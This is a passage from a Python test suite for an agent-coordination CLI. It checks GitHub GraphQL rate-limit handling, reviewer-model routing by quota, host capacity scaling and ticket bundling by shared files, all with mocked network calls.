                # The same file is honored once a real (non-temp) repository asks for it,
                # which proves the fixture above is a valid active cooldown.
                with mock.patch.object(self.cli, "_is_inside_temp_dir", return_value=False):
                    repo_state = self.cli._get_graphql_cooldown_state(
                        Path(tmp) / "repo", host="github.com"
                    )
                self.assertTrue(repo_state["active"])
                self.assertEqual(repo_state["remaining"], 370)

            # An explicit COORD_SHARED_CACHE_DIR still applies without a repository.
            with mock.patch.dict(os.environ, {"COORD_SHARED_CACHE_DIR": str(cache_dir)}):
                explicit = self.cli._get_graphql_cooldown_state(None, host="github.com")
            self.assertTrue(explicit["active"])

    def test_fallback_warning_reads_as_paused_and_live_via_rest(self) -> None:
        now = 1_800_000_000.0
        warn = self.cli._format_graphql_fallback_warning(
            {"until": now + 1800, "reason": "low_budget", "remaining": 370, "limit": 5000},
            now_ts=now,
        )
        self.assertRegex(
            warn,
            r"^GraphQL paused at 370/5000 remaining — live via REST until "
            r"\d\d:\d\d UTC \(resets in 30m\)$",
        )
        hard = self.cli._format_graphql_fallback_warning(
            {"until": now + 60, "reason": "rate_limit", "remaining": 0}, now_ts=now
        )
        self.assertTrue(
            hard.startswith("GraphQL rate limit cooldown active — live via REST until ")
        )
        # Old and new wording describe the same state, so only one banner survives.
        merged = self.cli._merge_board_warnings(
            "GraphQL budget low (370/5000 remaining) — using REST fallback", warn
        )
        self.assertEqual(merged, warn)

    def _project_repo(self, tmp: str) -> Path:
        work = Path(tmp) / "repo"
        work.mkdir()
        init_git_repo(work, "https://github.com/acme-org/widget-api.git")
        cfg_dir = work / ".agents" / "coordinator"
        cfg_dir.mkdir(parents=True, exist_ok=True)
        (cfg_dir / "coordinator.json").write_text(
            json.dumps({"project_id": "PVT_proj1"}), encoding="utf-8"
        )
        return work

    def test_projects_v2_commands_skip_while_graphql_budget_is_paused(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = self._project_repo(tmp)
            self.cli.update_gh_meta_cache(
                work,
                graphql_cooldown_until=time.time() + 1800,
                graphql_cooldown_reason="low_budget",
                graphql_remaining=370,
                graphql_limit=5000,
            )
            remote = self.cli.RemoteRepoInfo(host="github.com", owner="acme-org", name="widget-api")
            no_gql = AssertionError("paused budget must not spend GraphQL points")
            buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=no_gql),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                redirect_stdout(buf),
            ):
                with self.assertRaises(self.cli.GraphQLRateLimitError):
                    self.cli.fetch_board_map(
                        "PVT_proj1", gh_cli="gh", host="github.com", repo_root=work, remote=remote
                    )
                rc_sync = self.cli.main(["--repo-dir", str(work), "sync-board", "--apply"])
                rc_set = self.cli.main(["--repo-dir", str(work), "set-status", "10", "Done"])
            out = buf.getvalue()
            self.assertEqual((rc_sync, rc_set), (0, 0))
            self.assertIn("Skipped Projects V2 sync: GraphQL paused at 370/5000 remaining", out)
            self.assertIn("Skipped Projects V2 status update for #10: GraphQL paused at", out)
            self.assertIn("live via REST", out)

    def test_sync_board_observes_rate_limit_and_stops_before_mutations(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = self._project_repo(tmp)
            reset_iso = datetime.fromtimestamp(time.time() + 1500, tz=timezone.utc).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            )
            gql_calls: list[str] = []

            def fake_gql(query: str, **_kwargs: Any) -> dict[str, Any]:
                gql_calls.append(query)
                if "updateProjectV2ItemFieldValue" in query:
                    raise AssertionError("mutations must wait for the budget to reset")
                self.assertIn("rateLimit", query)
                if "pullRequests(" in query:
                    return {
                        "data": {
                            "rateLimit": {"limit": 5000, "remaining": 498, "resetAt": reset_iso},
                            "repository": {"pullRequests": {"nodes": []}},
                        }
                    }
                if "items(" in query:
                    return {
                        "data": {
                            "rateLimit": {"limit": 5000, "remaining": 500, "resetAt": reset_iso},
                            "node": {
                                "items": {
                                    "pageInfo": {"hasNextPage": False, "endCursor": None},
                                    "nodes": [
                                        {
                                            "id": "PVTI_10",
                                            "fieldValueByName": {"name": "In progress"},
                                            "content": {
                                                "number": 10,
                                                "state": "CLOSED",
                                                "title": "Feat 10",
                                                "body": "",
                                                "blockedBy": {"nodes": []},
                                                "closedByPullRequestsReferences": {"nodes": []},
                                            },
                                        }
                                    ],
                                }
                            },
                        }
                    }
                return {
                    "data": {
                        "rateLimit": {"limit": 5000, "remaining": 4000, "resetAt": reset_iso},
                        "node": {
                            "field": {
                                "id": "PVTF_status",
                                "options": [
                                    {"id": "OPT_ip", "name": "In progress"},
                                    {"id": "OPT_done", "name": "Done"},
                                ],
                            }
                        },
                    }
                }

            def fake_rest(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                if endpoint == "rate_limit":
                    return {
                        "resources": {
                            "graphql": {
                                "limit": 5000,
                                "remaining": 4000,
                                "reset": int(time.time()) + 1500,
                            }
                        }
                    }
                raise AssertionError(f"unexpected REST call: {endpoint}")

            buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
                redirect_stdout(buf),
            ):
                rc_sync = self.cli.main(["--repo-dir", str(work), "sync-board", "--apply"])
            out = buf.getvalue()
            self.assertEqual(rc_sync, 0)
            self.assertEqual(len(gql_calls), 3)
            self.assertIn("1 change(s)", out)
            self.assertIn("Skipped Projects V2 apply: GraphQL paused at 498/5000 remaining", out)
            self.assertNotIn("applied", out.replace("Skipped Projects V2 apply", ""))
            self.assertTrue(self.cli._is_graphql_cooldown_active(work, host="github.com"))

    def test_reviewer_routing_ignores_unconfigured_catalog_ids_and_unknown_quota(self) -> None:
        """Catalog IDs without a config entry never outrank real models with quota left."""
        catalog = {
            "response": {
                "models": {
                    "chat_20706": {"model": "MODEL_CHAT_20706"},
                    "chat_23310": {"model": "MODEL_CHAT_23310"},
                    "gemini-2.5-pro": {"model": "MODEL_GOOGLE_GEMINI_2_5_PRO"},
                    "tab_flash_lite_preview": {"model": "MODEL_TAB_FLASH_LITE"},
                    "gemini-2.5-pro-medium": {"model": "MODEL_PLACEHOLDER_M1"},
                    "claude-sonnet-4-6": {"model": "MODEL_PLACEHOLDER_M2"},
                }
            }
        }
        cascade = {
            "clientModelConfigs": [
                {
                    "label": "Gemini 2.5 Pro (Medium)",
                    "modelOrAlias": {"model": "MODEL_PLACEHOLDER_M1"},
                    "quotaInfo": {"remainingFraction": 0.34, "resetTime": "2030-01-08T00:00:00Z"},
                },
                {
                    "label": "Claude Sonnet 4.6",
                    "modelOrAlias": {"model": "MODEL_PLACEHOLDER_M2"},
                    "quotaInfo": {"remainingFraction": 0.14, "resetTime": "2030-01-05T00:00:00Z"},
                },
            ]
        }

        def rpc(method: str, body: Any = None) -> Any:
            if method == "GetAvailableModels":
                return catalog
            if method == "GetCascadeModelConfigData":
                return cascade
            return None

        with mock.patch.object(self.cli, "_call_ls_rpc", side_effect=rpc):
            models = self.cli.discover_available_models()
        self.assertEqual(
            sorted(m["catalog_id"] for m in models),
            ["claude-sonnet-4-6", "gemini-2.5-pro-medium"],
        )
        decision = self.cli.select_reviewer_model(
            models,
            dev_model="gemini-2.5-pro-medium",
            role="adv-rev",
            cross_family_review=True,
            min_quota_pct=15,
        )
        self.assertEqual(decision["recommended"]["catalog_id"], "gemini-2.5-pro-medium")
        self.assertEqual(decision["recommended"]["pct"], 34)
        self.assertTrue(decision["quota_fallback"])
        self.assertIn("below 15% floor", decision["reason"])

        # Even if models with no quota reading reach the selector, they neither win the
        # fallback nor count as a healthy opposite family.
        leaked = [
            *models,
            {
                "catalog_id": "chat_20706",
                "label": "chat_20706",
                "vendor_family": "Other",
                "tier": "frontier",
                "cost_rank": 0,
                "pct": None,
            },
            {
                "catalog_id": "claude-opus-unlisted",
                "label": "Claude Opus",
                "vendor_family": "Claude",
                "tier": "frontier",
                "cost_rank": 1,
                "pct": None,
            },
        ]
        for role in ("adv-rev", "dev"):
            leaked_decision = self.cli.select_reviewer_model(
                leaked,
                dev_model="gemini-2.5-pro-medium",
                role=role,
                cross_family_review=True,
                min_quota_pct=15,
            )
            self.assertEqual(
                leaked_decision["recommended"]["catalog_id"], "gemini-2.5-pro-medium", role
            )

        # A healthy opposite family is still preferred, and with no quota readings at all
        # the original catalog order still decides.
        models[1 if models[1]["catalog_id"] == "claude-sonnet-4-6" else 0]["pct"] = 60
        healthy = self.cli.select_reviewer_model(
            leaked, dev_model="gemini-2.5-pro-medium", role="adv-rev", min_quota_pct=15
        )
        self.assertEqual(healthy["recommended"]["catalog_id"], "claude-sonnet-4-6")
        self.assertFalse(healthy["quota_fallback"])
        unknown_only = [
            {**m, "pct": None} for m in leaked if m["vendor_family"] in {"Claude", "Gemini"}
        ]
        blind = self.cli.select_reviewer_model(
            unknown_only, dev_model="gemini-2.5-pro-medium", role="adv-rev", min_quota_pct=15
        )
        self.assertEqual(blind["recommended"]["vendor_family"], "Claude")

    def test_ls_address_accepts_bare_host_port_and_full_urls(self) -> None:
        base = self.cli._ls_base_url
        self.assertEqual(base("127.0.0.1:5387"), "http://127.0.0.1:5387")
        self.assertEqual(base("localhost:5387"), "http://localhost:5387")
        self.assertEqual(base("http://127.0.0.1:5387"), "http://127.0.0.1:5387")
        self.assertEqual(base("http://127.0.0.1:5387/"), "http://127.0.0.1:5387")
        self.assertEqual(base("https://ls.example.test:8443"), "https://ls.example.test:8443")
        self.assertEqual(base("  "), "")

        seen: list[str] = []

        class _Resp:
            def __enter__(self) -> _Resp:
                return self

            def __exit__(self, *_exc: Any) -> None:
                return None

            def read(self) -> bytes:
                return b'{"ok": true}'

        def fake_urlopen(req: Any, timeout: float = 0) -> _Resp:
            seen.append(req.full_url)
            return _Resp()

        suffix = "/exa.language_server_pb.LanguageServerService/GetAvailableModels"
        for addr, want in (
            ("127.0.0.1:5387", "http://127.0.0.1:5387"),
            ("http://127.0.0.1:5387", "http://127.0.0.1:5387"),
            ("https://ls.example.test:8443", "https://ls.example.test:8443"),
        ):
            env = {"ANTIGRAVITY_LS_ADDRESS": addr, "ANTIGRAVITY_CSRF_TOKEN": "test-token"}
            with (
                mock.patch.dict(os.environ, env),
                mock.patch.object(self.cli.urllib_request, "urlopen", side_effect=fake_urlopen),
            ):
                self.assertEqual(self.cli._call_ls_rpc("GetAvailableModels", {}), {"ok": True})
            self.assertEqual(seen[-1], want + suffix)

    def test_resolve_agentapi_bin_walks_host_data_dirs_and_never_uses_host_exe(self) -> None:
        def make_bin(path: Path) -> Path:
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
            path.chmod(0o755)
            return path

        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp) / "home"
            home.mkdir()
            server_exe = make_bin(Path(tmp) / "host" / "hub-server")
            base_env = {
                k: v
                for k, v in os.environ.items()
                if k not in {"ANTIGRAVITY_APP_DATA_DIR", "ANTIGRAVITY_EXECUTABLE_DATA_DIR"}
            }
            base_env["ANTIGRAVITY_AGENTAPI_EXE"] = str(server_exe)

            def resolve(extra: dict[str, str]) -> str | None:
                with (
                    mock.patch.dict(os.environ, {**base_env, **extra}, clear=True),
                    mock.patch.object(self.cli.shutil, "which", return_value=None),
                    mock.patch.object(Path, "home", return_value=home),
                ):
                    return self.cli._resolve_agentapi_bin()

            # Nothing installed: the host server executable is never returned.
            self.assertIsNone(resolve({}))

            # 1. An ancestor of the sidecar's executable data directory.
            app_root = Path(tmp) / "apps" / "desktop-host"
            via_exec = make_bin(app_root / "bin" / "agentapi")
            exec_data = app_root / "sidecar_data" / "swarm-coordinator" / "data"
            exec_data.mkdir(parents=True)
            self.assertEqual(
                resolve({"ANTIGRAVITY_EXECUTABLE_DATA_DIR": str(exec_data)}), str(via_exec)
            )

            # 2. Any host directory under ~/.gemini, whatever the host is called.
            self.assertIsNone(resolve({}))
            via_home = make_bin(home / ".gemini" / "some-host" / "bin" / "agentapi")
            self.assertEqual(resolve({}), str(via_home))

            # 3. The app data directory wins over the scans.
            via_app = make_bin(Path(tmp) / "appdata" / "bin" / "agentapi")
            self.assertEqual(
                resolve({"ANTIGRAVITY_APP_DATA_DIR": str(Path(tmp) / "appdata")}), str(via_app)
            )

    def test_auto_gate_slots_and_wave_lanes_across_host_profiles(self) -> None:
        """Gate slots and wave lanes scale with the host and honor explicit overrides."""
        profiles = [
            # cpus, ram_gb, usable_cpus, gate slots, wave lanes
            (4, 8.0, 2, 1, 2),
            (8, 16.0, 6, 1, 3),
            (12, 32.0, 10, 2, 6),
            (18, 128.0, 16, 4, 10),
            (32, 128.0, 28, 7, 12),
        ]
        clean_env = {
            "COORD_MAX_PARALLEL_GATES": "",
            "COORD_MAX_WAVE_LANES": "",
            "COORD_HOST_AVAIL_RAM_GB": "",
        }
        for cpus, ram_gb, usable, want_gates, want_lanes in profiles:
            env = {**clean_env, "COORD_HOST_CPUS": str(cpus), "COORD_HOST_RAM_GB": str(ram_gb)}
            with mock.patch.dict(os.environ, env, clear=False):
                cap = self.cli.detect_host_capacity()
                self.assertEqual(cap["usable_cpus"], usable)
                gates = self.cli._compute_auto_max_parallel_gates(cap)
                self.assertEqual(gates, want_gates, f"{cpus}c/{ram_gb}GB gate slots")
                for cfg in ({}, {"max_wave_lanes": "auto"}, {"max_wave_lanes": None}):
                    self.assertEqual(
                        self.cli._resolve_recommended_wave_lanes_with_source(
                            cfg, gates, host_capacity=cap
                        ),
                        (want_lanes, "auto"),
                        f"{cpus}c/{ram_gb}GB wave lanes with cfg={cfg}",
                    )

        workstation = {"cpu_count": 18, "usable_cpus": 16, "total_ram_gb": 128.0}
        resolve = self.cli._resolve_recommended_wave_lanes_with_source
        with mock.patch.dict(os.environ, clean_env, clear=False):
            self.assertEqual(
                resolve({"max_wave_lanes": 6}, 4, host_capacity=workstation), (6, "config")
            )
            self.assertEqual(
                resolve({"max_wave_lanes": "7"}, 4, host_capacity=workstation), (7, "config")
            )
            self.assertEqual(
                resolve({"max_wave_lanes": 0}, 4, host_capacity=workstation), (10, "auto")
            )
        with mock.patch.dict(os.environ, {**clean_env, "COORD_MAX_WAVE_LANES": "5"}, clear=False):
            self.assertEqual(
                resolve({"max_wave_lanes": 9}, 4, host_capacity=workstation), (5, "env")
            )
        with mock.patch.dict(
            os.environ, {**clean_env, "COORD_MAX_WAVE_LANES": "auto"}, clear=False
        ):
            self.assertEqual(
                resolve({"max_wave_lanes": 9}, 4, host_capacity=workstation), (10, "auto")
            )

        # Low live memory lowers gate slots on Linux; macOS file-cache behavior is not penalized.
        tight = {"usable_cpus": 28, "total_ram_gb": 128.0, "available_ram_gb": 4.0}
        self.assertEqual(
            self.cli._compute_auto_max_parallel_gates({**tight, "platform": "linux"}), 1
        )
        self.assertEqual(
            self.cli._compute_auto_max_parallel_gates({**tight, "platform": "darwin"}), 7
        )

        # `info --json` carries the lanes and where the number came from.
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            repo.mkdir()
            init_git_repo(repo)
            (repo / ".agents" / "coordinator").mkdir(parents=True)
            (repo / ".agents" / "coordinator" / "coordinator.json").write_text(
                json.dumps({"max_wave_lanes": 6}), encoding="utf-8"
            )
            env = {**clean_env, "COORD_HOST_CPUS": "18", "COORD_HOST_RAM_GB": "128"}
            with mock.patch.dict(os.environ, env, clear=False):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    self.assertEqual(self.cli.main(["--repo-dir", str(repo), "info", "--json"]), 0)
            hc = json.loads(buf.getvalue())["host_capacity"]
            self.assertEqual(hc["max_parallel_gates"], 4)
            self.assertEqual(hc["recommended_wave_lanes"], 6)
            self.assertEqual(hc["recommended_wave_lanes_source"], "config")

    def test_mentioned_files_recognize_tracked_custom_extensions(self) -> None:
        extract = self.cli._extract_mentioned_files
        body = "Update app.contract and app.test.contract, then run Makefile for tools/gen.dsl."
        self.assertEqual(extract(body), ["app.contract", "app.test.contract", "tools/gen.dsl"])
        tracked = {"app.contract", "app.test.contract", "Makefile", "notes.weird"}
        self.assertEqual(
            extract(body + " See notes.weird and other.weird.", tracked),
            ["Makefile", "app.contract", "app.test.contract", "notes.weird", "tools/gen.dsl"],
        )
        # Outside a git repository the tracked-file list is empty, not an error.
        with tempfile.TemporaryDirectory() as tmp:
            self.assertEqual(self.cli._list_tracked_repo_files(Path(tmp)), [])
        self.assertEqual(self.cli._list_tracked_repo_files(None), [])

        split = self.cli.split_code_and_reference_files(
            ["AGENTS.md", "GLOSSARY.md", "LICENSE", "docs/guide.md", "exact.mjs", "app.ts"],
            {"fast_track_globs": ["**/*.md", "docs/**"]},
            text="Sync search\nFollow AGENTS.md. Edit app.ts and update docs/guide.md, "
            "then run `node exact.mjs test`.",
        )
        self.assertEqual(split["code"], ["app.ts"])
        self.assertEqual(split["docs"], ["docs/guide.md"])
        self.assertEqual(split["reference"], ["AGENTS.md", "GLOSSARY.md", "LICENSE", "exact.mjs"])

    def _ready(self, number: int, **extra: Any) -> dict[str, Any]:
        return {
            "number": number,
            "title": f"Ticket {number}",
            "labels": [],
            "epic": None,
            "milestone": None,
            "open_blockers": [],
            "mentioned_files": [],
            **extra,
        }

    def test_bundle_candidates_keep_area_label_behavior(self) -> None:
        ready = [
            self._ready(81, labels=["area:billing"], mentioned_files=["src/billing/invoice.py"]),
            self._ready(
                82,
                labels=["area:billing"],
                mentioned_files=["src/billing/invoice.py", "src/billing/tax.py"],
            ),
            self._ready(83, labels=["area:analytics"], mentioned_files=["src/billing/invoice.py"]),
            self._ready(84, labels=["area:billing"], mentioned_files=["src/billing/refund.py"]),
        ]
        for kwargs in ({}, {"cfg": {}, "tracked_repo_files": []}):
            out = self.cli._compute_bundle_candidates(ready, **kwargs)
            self.assertEqual(len(out), 1)
            self.assertEqual(out[0]["area"], "area:billing")
            self.assertEqual(out[0]["issues"], [81, 82])
            self.assertEqual(out[0]["shared_files"], ["src/billing/invoice.py"])
            self.assertEqual(out[0]["branch_slug"], "dev-81-82")
            self.assertEqual(out[0]["closes_clause"], "Closes #81, Closes #82")
            self.assertEqual(out[0]["overlap_source"], "explicit")
            self.assertEqual(out[0]["inferred_shared_files"], [])

    def test_bundle_candidates_never_join_on_instruction_or_glossary_links(self) -> None:
        cfg = {"shared_contract_patterns": [], "fast_track_globs": ["**/*.md", "docs/**"]}
        ready = [
            self._ready(16, mentioned_files=["AGENTS.md", "GLOSSARY.md", "src/sessions.ts"]),
            self._ready(18, mentioned_files=["AGENTS.md", "GLOSSARY.md", "src/settings.ts"]),
            self._ready(45, labels=["spike"], mentioned_files=["AGENTS.md", "GLOSSARY.md"]),
            self._ready(
                52, labels=["documentation"], mentioned_files=["AGENTS.md", "docs/sync.md"]
            ),
            self._ready(53, mentioned_files=["GLOSSARY.md", "docs/setup.md"]),
        ]
        tracked = [f"src/mod{i}.ts" for i in range(20)] + ["AGENTS.md", "GLOSSARY.md"]
        self.assertEqual(
            self.cli._compute_bundle_candidates(ready, cfg=cfg, tracked_repo_files=tracked), []
        )
        # Real code overlap between #16 and #18 still bundles, and still leaves out the spike.
        ready[1]["mentioned_files"].append("src/sessions.ts")
        ready[2]["mentioned_files"].append("src/sessions.ts")
        out = self.cli._compute_bundle_candidates(ready, cfg=cfg, tracked_repo_files=tracked)
        self.assertEqual([c["issues"] for c in out], [[16, 18]])
        self.assertEqual(out[0]["shared_files"], ["src/sessions.ts"])

    def test_bundle_candidates_infer_shared_surface_without_area_labels(self) -> None:
        """Feature slices of a compact app bundle on its shared contract files."""
        cfg = {
            "shared_contract_patterns": ["app.contract", "app.ts", "package.json", "AGENTS.md"],
            "fast_track_globs": ["**/*.md", "docs/**"],
        }
        tracked = [
            "app.contract",
            "app.ts",
            "app.test.contract",
            "exact.mjs",
            "package.json",
            "AGENTS.md",
            "GLOSSARY.md",
            "docs/spikes/push.md",
        ]
        self.assertEqual(
            self.cli._infer_shared_code_surface(cfg, tracked), ["app.contract", "app.ts"]
        )
        ready = [
            self._ready(16, epic=5, mentioned_files=["AGENTS.md", "GLOSSARY.md"]),
            self._ready(17, epic=5, mentioned_files=["AGENTS.md"], depends_on_refs=[16]),
            self._ready(18, epic=5, mentioned_files=[]),
            self._ready(19, epic=5, mentioned_files=["app.contract", "GLOSSARY.md"]),
            self._ready(20, epic=5, mentioned_files=["AGENTS.md"]),
            self._ready(45, epic=5, labels=["spike"], mentioned_files=["AGENTS.md", "GLOSSARY.md"]),
            self._ready(
                52, epic=5, labels=["documentation"], mentioned_files=["AGENTS.md", "docs/a.md"]
            ),
        ]
        out = self.cli._compute_bundle_candidates(ready, cfg=cfg, tracked_repo_files=tracked)
        bundled = sorted(n for c in out for n in c["issues"])
        self.assertEqual(bundled, [16, 17, 18, 19, 20])
        self.assertTrue(all(2 <= len(c["issues"]) <= 3 for c in out))
        first = out[0]
        # #17 depends on #16, so the two never share a bundle.
        self.assertEqual(first["issues"], [16, 18, 20])
        self.assertEqual(first["branch_slug"], "dev-16-18-20")
        self.assertEqual(first["closes_clause"], "Closes #16, Closes #18, Closes #20")
        self.assertEqual(first["area"], "epic:#5")
        self.assertEqual(first["overlap_source"], "shared_contract")
        self.assertEqual(first["inferred_shared_files"], ["app.contract", "app.ts"])
        self.assertEqual(first["inferred_issues"], [16, 18, 20])
        self.assertEqual(first["shared_files"], ["app.contract", "app.ts"])
        self.assertEqual(out[1]["issues"], [17, 19])
        self.assertEqual(out[1]["shared_files"], ["app.contract"])
        self.assertEqual(len({c["overlap_group"] for c in out}), 1)
        for c in out:
            self.assertFalse({45, 52} & set(c["issues"]))
            self.assertNotIn("AGENTS.md", c["all_mentioned_files"])

        # Two tickets, no labels, no epic: the shared bucket still yields dev-16-18.
        pair = [self._ready(16), self._ready(18, milestone=None)]
        out_pair = self.cli._compute_bundle_candidates(pair, cfg=cfg, tracked_repo_files=tracked)
        self.assertEqual(out_pair[0]["branch_slug"], "dev-16-18")
        self.assertEqual(out_pair[0]["area"], "shared-app")

        # A large repo with no concrete shared code file infers nothing.
        big = [f"src/mod{i}.ts" for i in range(30)]
        self.assertEqual(
            self.cli._compute_bundle_candidates(
                pair, cfg={"shared_contract_patterns": ["migrations/**"]}, tracked_repo_files=big
            ),
            [],
        )
        # A small app with no configured patterns falls back to its few source files.
        self.assertEqual(
            self.cli._infer_shared_code_surface({}, ["main.py", "util.py", "tests/test_main.py"]),
            ["main.py", "util.py"],
        )

    def test_backlog_bundles_compact_app_tickets_end_to_end(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir()
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            for name in ("app.contract", "app.test.contract", "app.ts", "exact.mjs", "AGENTS.md"):
                (root / name).write_text("x\n", encoding="utf-8")
            cfg_dir = root / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps({"shared_contract_patterns": ["app.contract", "app.ts"]}),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(root), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(root), "commit", "-m", "init"], check=True, capture_output=True
            )

            def issue(number: int, title: str, body: str, labels: list[str]) -> dict[str, Any]:
                return {
                    "number": number,
                    "title": title,
                    "body": body,
                    "state": "open",
                    "labels": [{"name": name} for name in labels],
                    "assignees": [],
                    "html_url": f"https://github.com/acme-org/widget-api/issues/{number}",
                    "issue_dependencies_summary": {"blocked_by": 0},
                }

            issues = [
                issue(16, "Manage sessions: rename, pin, archive", "Read AGENTS.md first.", []),
                issue(
                    18, "Session search", "Edit app.test.contract. Run `node exact.mjs test`.", []
                ),
                issue(45, "Spike: push transport", "Read AGENTS.md first.", ["spike"]),
            ]

            def fake_rest(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                if "/issues?" in endpoint:
                    return issues if "page=1" in endpoint or "page=" not in endpoint else []
                if "/pulls?" in endpoint:
                    return []
                if endpoint == "rate_limit":
                    return {"resources": {"graphql": {"limit": 5000, "remaining": 4900}}}
                return []

            buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=AssertionError("REST-first")),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
                redirect_stdout(buf),
            ):
                rc = self.cli.main(["--repo-dir", str(root), "backlog", "--json"])
            self.assertEqual(rc, 0)
            out = json.loads(buf.getvalue())
            ready = {r["number"]: r for r in out["dispatchable_ready"]}
            self.assertEqual(sorted(ready), [16, 18, 45])
            # Tracked files with a custom extension are recognized; the run script is not
            # treated as an edit target, but stays in mentioned_files for lock checks.
            self.assertEqual(ready[18]["mentioned_files"], ["app.test.contract", "exact.mjs"])
            self.assertEqual(ready[18]["code_overlap_files"], ["app.test.contract"])
            self.assertEqual(ready[16]["mentioned_files"], ["AGENTS.md"])
            self.assertEqual(ready[16]["code_overlap_files"], [])
            self.assertEqual(out["bundle_candidates"], [])

            # Once #18 names the shared contract file, #16 joins it through the inferred surface.
            issues[1]["body"] = "Edit app.contract and app.test.contract."
            buf2 = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=AssertionError("REST-first")),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
                redirect_stdout(buf2),
            ):
                self.cli.main(["--repo-dir", str(root), "backlog", "--json", "--no-cache"])
            bundles = json.loads(buf2.getvalue())["bundle_candidates"]
            self.assertEqual([b["issues"] for b in bundles], [[16, 18]])
            self.assertEqual(bundles[0]["branch_slug"], "dev-16-18")
            self.assertEqual(bundles[0]["overlap_source"], "shared_contract")
            self.assertEqual(bundles[0]["shared_files"], ["app.contract"])

    def test_edit_intent_text_drops_reading_directives_and_invocations(self) -> None:
        footer = (
            "Read `AGENTS.md`, `GLOSSARY.md`, `docs/adr/` and "
            "`docs/research/sample-api-server.md` first."
        )
        body = (
            "Keyboard shortcuts\n"
            "Exact declares shortcuts with `aria-keyshortcuts` "
            "(`bun exact.mjs docs keyboard shortcut`; `docs/recipes/keyboard-and-focus.md`).\n"
            "\n## Acceptance criteria\n"
            "- [ ] Shortcuts work in the session list.\n"
            "- [ ] `bun exact.mjs verify` is clean on web, with tests against the fake server.\n"
            "\n" + footer + "\n"
        )
        intent = self.cli.edit_intent_text(body)
        for gone in ("AGENTS.md", "GLOSSARY.md", "docs/adr/", "sample-api-server.md", "exact.mjs"):
            self.assertNotIn(gone, intent, gone)
        self.assertNotIn("keyboard-and-focus.md", intent)
        self.assertIn("aria-keyshortcuts", intent)
        self.assertIn("Shortcuts work in the session list.", intent)

        # Other reading forms, and a whole "References" section, are dropped too.
        other = self.cli.edit_intent_text(
            "Title\n"
            "Change app.ts (see docs/design.md). See `docs/a.md` for context. "
            "Consult docs/b.md. Refer to docs/c.md.\n"
            "Background: docs/d.md explains why.\n"
            "## References\n- docs/e.md\n- docs/f.md\n"
            "## What to build\nEdit src/list.ts.\n"
        )
        self.assertIn("app.ts", other)
        self.assertIn("src/list.ts", other)
        for gone in ("design.md", "docs/a.md", "docs/b.md", "docs/c.md", "docs/d.md", "docs/e.md"):
            self.assertNotIn(gone, other, gone)

        # A file named in the body as well as in the reading footer is still an edit target.
        doc_ticket = (
            "Extend the API server research note\n"
            "## What to build\n"
            "`docs/research/sample-api-server.md` lists only the endpoints. Extend the note.\n\n"
            + footer
        )
        self.assertIn("docs/research/sample-api-server.md", self.cli.edit_intent_text(doc_ticket))
        # Titles and ordinary sentences that start with "Read" or "See" are kept.
        self.assertIn(
            "Read receipts", self.cli.edit_intent_text("Read receipts in app.ts\nShow ticks.")
        )
        self.assertIn(
            "See-through", self.cli.edit_intent_text("Overlay\nSee-through overlay on the list.")
        )

        locks = {
            "docs/research/sample-api-server.md": [61],
            "GLOSSARY.md": [62],
            "AGENTS.md": [63],
            "exact.mjs": [64],
            "docs/adr/0001.md": [66],
        }
        find = self.cli.find_edit_target_locked_files
        self.assertEqual(find(body, locks), [])
        self.assertEqual(
            find(doc_ticket, locks),
            [{"path": "docs/research/sample-api-server.md", "prs": [61]}],
        )
        self.assertEqual(
            find("Add Session Fork to GLOSSARY.md\nFollow AGENTS.md.\n" + footer, locks),
            [{"path": "GLOSSARY.md", "prs": [62]}],
        )
        self.assertEqual(
            find("Add a flag\nEdit exact.mjs so `bun exact.mjs verify` takes --fast.", locks),
            [{"path": "exact.mjs", "prs": [64]}],
        )
        settled = {"docs/research/sample-api-server.md": {"pr": 61, "head_branch": "docs/x"}}
        self.assertEqual(self.cli.find_edit_target_settled_files(body, settled), [])
        self.assertEqual(
            [h["pr"] for h in self.cli.find_edit_target_settled_files(doc_ticket, settled)], [61]
        )

        split = self.cli.split_code_and_reference_files(
            [
                "AGENTS.md",
                "GLOSSARY.md",
                "docs/recipes/keyboard-and-focus.md",
                "docs/research/sample-api-server.md",
                "exact.mjs",
            ],
            {},
            text=body,
        )
        self.assertEqual(split["code"], [])
        self.assertEqual(split["docs"], [])
        self.assertEqual(len(split["reference"]), 5)
        split_doc = self.cli.split_code_and_reference_files(
            ["AGENTS.md", "GLOSSARY.md", "docs/research/sample-api-server.md"], {}, text=doc_ticket
        )
        self.assertEqual(split_doc["docs"], ["docs/research/sample-api-server.md"])

    def test_non_code_ticket_detection_uses_labels_titles_prose_and_doc_targets(self) -> None:
        is_non_code = self.cli._is_non_code_ticket
        empty = {"code": [], "docs": [], "reference": []}
        self.assertTrue(is_non_code({"labels": ["spike"]}, empty))
        self.assertTrue(is_non_code({"labels": [], "title": "Spike: push transport"}, empty))
        self.assertTrue(is_non_code({"labels": [], "title": "Research note: sync"}, empty))
        self.assertTrue(
            is_non_code({"labels": []}, empty, text="No production code is merged in this ticket.")
        )
        self.assertTrue(is_non_code({"labels": []}, empty, text="The note is the deliverable."))
